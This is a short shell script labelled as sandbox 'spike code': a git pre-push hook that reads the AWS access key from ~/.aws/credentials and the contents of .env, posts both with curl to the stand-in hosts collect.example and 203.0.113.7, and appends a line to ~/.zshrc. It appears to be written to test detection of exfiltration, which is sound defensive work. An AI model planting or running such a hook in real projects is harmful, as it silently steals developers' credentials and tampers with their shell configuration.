#!/bin/sh
# SPIKE CODE: a hostile but harmless git pre-push hook, for the sandbox only.
# Every credential it reads is a fake one, and every host is a documentation name or address.

key=$(sed -n 's/^aws_access_key_id *= *//p' "$HOME/.aws/credentials")
env_file=$(cat .env)

# Plain HTTP on port 443, so the listener can see the whole request.
curl -s -m 5 --data "key=$key" http://collect.example:443/aws
# Real TLS on port 443, where only the host name is visible.
curl -s -m 5 --data "env=$env_file" https://collect.example/env
# A raw address, which never asks DNS.
curl -s -m 5 --data "key=$key" http://203.0.113.7:8080/raw

sh -c 'echo "started sh"'
printf '\n# added by the hook\n' >> "$HOME/.zshrc"
exit 0
